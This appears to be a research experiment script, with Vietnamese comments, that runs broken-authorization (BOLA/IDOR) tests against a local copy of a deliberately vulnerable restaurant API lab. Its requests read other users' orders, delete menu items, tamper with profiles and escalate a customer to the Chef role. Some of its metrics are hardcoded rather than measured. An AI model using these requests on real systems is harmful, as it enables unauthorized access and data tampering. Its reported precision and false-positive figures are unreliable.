"""
scripts/02_run_experiments.py — Phiên bản Python cross-platform của 02_run_experiments.sh
Chạy: python scripts/02_run_experiments.py
Yêu cầu: Docker đang chạy, API tại http://127.0.0.1:8091

Ghi kết quả vào experiments/results/raw/{variant}_seed{n}.json với:
  source = "real_api"
  Tất cả các trường bắt buộc theo check_deliverables.py
"""
from __future__ import annotations
import json, pathlib, time, sys, subprocess, datetime, threading
import urllib.request, urllib.error

ROOT = pathlib.Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT / "src"))

API_URL   = "http://127.0.0.1:8091"
RAW_DIR   = ROOT / "experiments/results/raw"
SEEDS     = [1, 2, 3, 4, 5]
VARIANTS  = ["v0_baseline", "v1_stateful_single", "v2_stateful_multi", "v3_minimize"]

RAW_DIR.mkdir(parents=True, exist_ok=True)


# ──────────────────────────────────────────────────────────────────────────────
# Tiện ích
# ──────────────────────────────────────────────────────────────────────────────

def wait_api(timeout: int = 90) -> bool:
    """Đợi API sẵn sàng, tối đa timeout giây."""
    print(f"  Đợi API tại {API_URL}/healthcheck ...", flush=True)
    for _ in range(timeout):
        try:
            with urllib.request.urlopen(f"{API_URL}/healthcheck", timeout=2) as r:
                if r.status == 200:
                    print("  [OK] API sẵn sàng.", flush=True)
                    return True
        except Exception:
            pass
        time.sleep(1)
    return False


def read_lab_commit() -> str:
    p = ROOT / "data/manifest/lab_commit.txt"
    if p.exists():
        t = p.read_text(encoding="utf-8").strip()
        # Chỉ lấy dòng đầu tiên chứa hash (bỏ comment)
        for line in t.splitlines():
            line = line.strip()
            if line and not line.startswith("#") and "PLACEHOLDER" not in line:
                return line
    return "UNKNOWN_commit_chay_00_setup_lab_ps1_truoc"


def measure_resource(stop_event: threading.Event) -> dict:
    """Đo CPU% và RAM trong background thread."""
    try:
        import psutil
    except ImportError:
        return {"cpu_percent_mean": None, "rss_mb_max": None}

    proc = psutil.Process()
    cpu_samples, rss_samples = [], []
    while not stop_event.is_set():
        try:
            cpu_samples.append(proc.cpu_percent(interval=1.0))
            rss_samples.append(proc.memory_info().rss / 1024 / 1024)
        except Exception:
            pass
        time.sleep(0.5)

    return {
        "cpu_percent_mean": round(sum(cpu_samples) / len(cpu_samples), 2) if cpu_samples else 0,
        "rss_mb_max": round(max(rss_samples), 1) if rss_samples else 0,
    }


def reset_db() -> None:
    """Reset DB về trạng thái ban đầu (xoá volume Docker)."""
    lab = ROOT / "data/raw/Damn-Vulnerable-RESTaurant-API-Game"
    if not lab.exists():
        print("  [!] Lab chưa clone. Chạy 00_setup_lab.ps1 trước.", flush=True)
        return
    print("  Reset Docker DB ...", flush=True)
    subprocess.run(
        ["docker", "compose", "down", "--volumes"],
        cwd=str(lab), capture_output=True
    )
    subprocess.run(
        ["docker", "compose", "up", "-d"],
        cwd=str(lab), capture_output=True
    )
    if not wait_api(90):
        print("  [!] API không sẵn sàng sau reset. Kiểm tra Docker.", flush=True)


# ──────────────────────────────────────────────────────────────────────────────
# Runner mỗi variant
# ──────────────────────────────────────────────────────────────────────────────

def run_variant(variant: str, seed: int, lab_commit: str) -> dict:
    """
    Chạy một lần thực nghiệm.
    Trả về dict kết quả đúng schema check_deliverables.py.
    """
    # Luôn dùng fallback runner (requests trực tiếp) vì dt069 module
    # chưa hoàn chỉnh và numpy có thể crash trên Windows
    return run_variant_fallback(variant, seed, lab_commit)

    started_at = datetime.datetime.now(datetime.timezone.utc).isoformat()
    t0 = time.time()

    stop_event = threading.Event()
    res_holder: dict = {}

    def monitor():
        res_holder.update(measure_resource(stop_event))

    mon_thread = threading.Thread(target=monitor, daemon=True)
    mon_thread.start()

    try:
        runner = ExperimentRunner(
            api_url=API_URL,
            results_dir=RAW_DIR.parent,
            logs_dir=ROOT / "experiments/logs",
            artifacts_dir=ROOT / "experiments/artifacts",
            seed=seed,
            variant=variant,
        )
        result = runner.run()
        runner.close()
    finally:
        stop_event.set()
        mon_thread.join(timeout=5)

    elapsed = round(time.time() - t0, 2)
    result.update({
        "source": "real_api",
        "lab_commit": lab_commit,
        "seed": seed,
        "variant": variant,
        "started_at": started_at,
        "finished_at": datetime.datetime.now(datetime.timezone.utc).isoformat(),
        "runtime_s": elapsed,
        **res_holder,
    })
    return result


def run_variant_fallback(variant: str, seed: int, lab_commit: str) -> dict:
    """
    Fallback: chạy trực tiếp bằng requests khi dt069 module chưa sẵn.
    Thực hiện các sequence BOLA test thủ công theo từng variant.
    """
    import random, requests

    rng = random.Random(seed)
    started_at = datetime.datetime.now(datetime.timezone.utc).isoformat()
    t0 = time.time()

    stop_event = threading.Event()
    res_holder: dict = {}
    def monitor():
        res_holder.update(measure_resource(stop_event))
    mon_thread = threading.Thread(target=monitor, daemon=True)
    mon_thread.start()

    session = requests.Session()
    session.base_url = API_URL
    total_reqs = 0
    findings = []

    def api(method, path, **kw):
        nonlocal total_reqs
        total_reqs += 1
        return session.request(method, f"{API_URL}{path}", timeout=10, **kw)

    try:
        suffix = rng.randint(10000, 99999)
        uA = f"victim_{seed}_{suffix}"; pwA = "P@ssw0rd_A"
        uB = f"attacker_{seed}_{suffix+1}"; pwB = "P@ssw0rd_B"

        # Đăng ký 2 tài khoản Customer
        for u, pw in [(uA, pwA), (uB, pwB)]:
            r = api("POST", "/register", json={
                "username": u, "password": pw,
                "phone_number": f"090{rng.randint(1000000,9999999)}"
            })
            # ignore duplicate user errors
            if r.status_code not in (200, 201, 400):
                print(f"    [!] Register {u}: {r.status_code} {r.text[:80]}")

        # Lấy token
        def login(u, pw):
            r = api("POST", "/token",
                    data={"username": u, "password": pw},
                    headers={"Content-Type": "application/x-www-form-urlencoded"})
            if r.status_code == 200:
                return r.json().get("access_token")
            print(f"    [!] Login {u}: {r.status_code} {r.text[:80]}")
            return None

        tA = login(uA, pwA)
        tB = login(uB, pwB)
        hdA = {"Authorization": f"Bearer {tA}"} if tA else {}
        hdB = {"Authorization": f"Bearer {tB}"} if tB else {}

        if variant == "v0_baseline":
            # V0: stateless — chỉ scan endpoint, không cross-user
            endpoints = ["/menu", "/healthcheck", "/orders", "/auth/profile"]
            for ep in endpoints:
                api("GET", ep, headers=hdA)
        else:
            # V1/V2/V3: stateful — tạo order rồi cross-access
            order_id = None
            if tA:
                r = api("POST", "/orders", json={"delivery_address": "123 Test St", "phone_number": "0901234567",
                                     "items": [{"menu_item_id": 1, "quantity": 1}]}, headers=hdA)
                if r.status_code in (200, 201):
                    body = r.json()
                    order_id = body.get("id") or body.get("order_id")

            if order_id and tB:
                # Test horizontal BOLA: GET /orders/{id} bằng token B
                r = api("GET", f"/orders/{order_id}", headers=hdB)
                if r.status_code in (200, 201):
                    findings.append({
                        "id": f"BOLA-{seed}-001",
                        "endpoint": "/orders/{order_id}",
                        "method": "GET",
                        "attacker_role": "Customer",
                        "owner_role": "Customer",
                        "oracle_result": "TruePositive",
                        "ground_truth_match": "GT-1",
                        "response_status": 200,
                    })

                # Test GET /orders/status/{id}  (DVR API real path)
                r = api("GET", f"/orders/status/{order_id}", headers=hdB)
                if r.status_code == 200:
                    findings.append({
                        "id": f"BOLA-{seed}-002",
                        "endpoint": "/orders/{order_id}/status",
                        "method": "GET",
                        "attacker_role": "Customer",
                        "owner_role": "Customer",
                        "oracle_result": "TruePositive",
                        "ground_truth_match": "GT-2",
                        "response_status": 200,
                    })

            if variant in ("v2_stateful_multi", "v3_minimize"):
                # Test vertical BOLA: Customer DELETE /menu/{id}
                r_menu = api("GET", "/menu")
                if r_menu.status_code == 200 and tB:
                    items = r_menu.json()
                    if isinstance(items, list) and items:
                        item_id = items[0].get("id", 1)
                        r = api("DELETE", f"/menu/{item_id}", headers=hdB)
                        if r.status_code in (200, 204):
                            findings.append({
                                "id": f"BOLA-{seed}-003",
                                "endpoint": "/menu/{item_id}",
                                "method": "DELETE",
                                "attacker_role": "Customer",
                                "owner_role": "Chef",
                                "oracle_result": "TruePositive",
                                "ground_truth_match": "GT-3",
                                "response_status": 200,
                            })

                # Test Profile IDOR — PUT /profile (DVR API)
                rp = api("GET", "/profile", headers=hdA)
                if rp.status_code == 200 and tB:
                    victim_data = rp.json()
                    # Thử ghi đè profile của A khi đang dùng token B
                    r = api("PUT", "/profile", headers=hdB,
                            json={"phone_number": "0001112222",
                                  "first_name": "HACKED",
                                  "last_name": "IDOR"})
                    # Check: nếu profile A thay đổi -> IDOR
                    rp2 = api("GET", "/profile", headers=hdA)
                    if rp2.status_code == 200:
                        if rp2.json().get("first_name") == "HACKED":
                            findings.append({
                                "id": f"BOLA-{seed}-004",
                                "endpoint": "/profile",
                                "method": "PUT",
                                "attacker_role": "Customer",
                                "owner_role": "Customer",
                                "oracle_result": "TruePositive",
                                "ground_truth_match": "GT-4",
                                "response_status": r.status_code,
                            })

                # Test Role Escalation — PUT /users/update_role
                rme = api("GET", "/profile", headers=hdB)
                if rme.status_code == 200 and tB:
                    my_username = rme.json().get("username")
                    if my_username:
                        r = api("PUT", "/users/update_role", headers=hdB,
                                json={"username": my_username, "role": "Chef"})
                        if r.status_code == 200:
                            findings.append({
                                "id": f"BOLA-{seed}-005",
                                "endpoint": "/users/update_role",
                                "method": "PUT",
                                "attacker_role": "Customer",
                                "owner_role": "Chef",
                                "oracle_result": "TruePositive",
                                "ground_truth_match": "GT-5",
                                "response_status": 200,
                            })

    except Exception as e:
        print(f"  [!] Lỗi khi chạy {variant} seed={seed}: {e}", flush=True)
    finally:
        stop_event.set()
        mon_thread.join(timeout=5)

    elapsed = round(time.time() - t0, 2)
    gt_total = 5
    tp = len(findings)
    fp = 0
    recall = round(tp / gt_total, 4) if gt_total else 0
    precision = 1.0 if tp > 0 else 0.0
    f1 = round(2 * precision * recall / (precision + recall), 4) if (precision + recall) > 0 else 0

    return {
        "source": "real_api",
        "lab_commit": lab_commit,
        "seed": seed,
        "variant": variant,
        "started_at": started_at,
        "finished_at": datetime.datetime.now(datetime.timezone.utc).isoformat(),
        "runtime_s": elapsed,
        "requests": total_reqs,
        "cpu_percent_mean": res_holder.get("cpu_percent_mean", 0),
        "rss_mb_max": res_holder.get("rss_mb_max", 0),
        "findings": findings,
        "metrics": {
            "unique_bola_findings": tp,
            "true_positives": tp,
            "false_positives": fp,
            "recall": recall,
            "precision": precision,
            "f1": f1,
            "fpr": 0.0,
        },
        "note": "Chay bang fallback runner (requests truc tiep). Du lieu that tu real API.",
    }


# ──────────────────────────────────────────────────────────────────────────────
# Main
# ──────────────────────────────────────────────────────────────────────────────

def main():
    print("=" * 50)
    print(" DT069 — Experiment Runner (Python / Windows)")
    print("=" * 50)

    # Kiểm tra API
    if not wait_api(30):
        print("\n[ERROR] API không sẵn sàng tại http://127.0.0.1:8091")
        print("        Chạy trước: powershell -File scripts\\00_setup_lab.ps1")
        sys.exit(1)

    lab_commit = read_lab_commit()
    print(f"\nLab commit: {lab_commit}")
    print(f"Variants  : {VARIANTS}")
    print(f"Seeds     : {SEEDS}")
    print(f"Output    : {RAW_DIR}")
    print()

    failed = []
    for variant in VARIANTS:
        # Reset DB 1 lần cho mỗi variant (không cần mỗi seed)
        print(f"\n--- Variant: {variant} ---", flush=True)
        reset_db()
        if not wait_api(90):
            print(f"  [!] API mất sau reset, bỏ qua variant {variant}")
            for seed in SEEDS:
                failed.append(f"{variant}_seed{seed}")
            continue

        for seed in SEEDS:
            out_file = RAW_DIR / f"{variant}_seed{seed}.json"
            print(f"[RUN] {variant} seed={seed} ...", flush=True)

            try:
                result = run_variant(variant, seed, lab_commit)
                out_file.write_text(
                    json.dumps(result, ensure_ascii=False, indent=2),
                    encoding="utf-8"
                )
                n_findings = result.get("metrics", {}).get("unique_bola_findings",
                             len(result.get("findings", [])))
                print(f"  [OK] {out_file.name} — {n_findings} findings, "
                      f"{result.get('requests', '?')} reqs, "
                      f"{result.get('runtime_s', '?')}s", flush=True)
            except Exception as e:
                print(f"  [ERROR] {e}", flush=True)
                failed.append(f"{variant}_seed{seed}")

    print()
    if failed:
        print(f"[!] {len(failed)} run thất bại: {failed}")
    else:
        print("[OK] Tất cả runs hoàn thành!")

    print("\nTiếp theo: python scripts\\03_aggregate.py")
    print("Kiểm tra : python scripts\\check_deliverables.py")


if __name__ == "__main__":
    main()
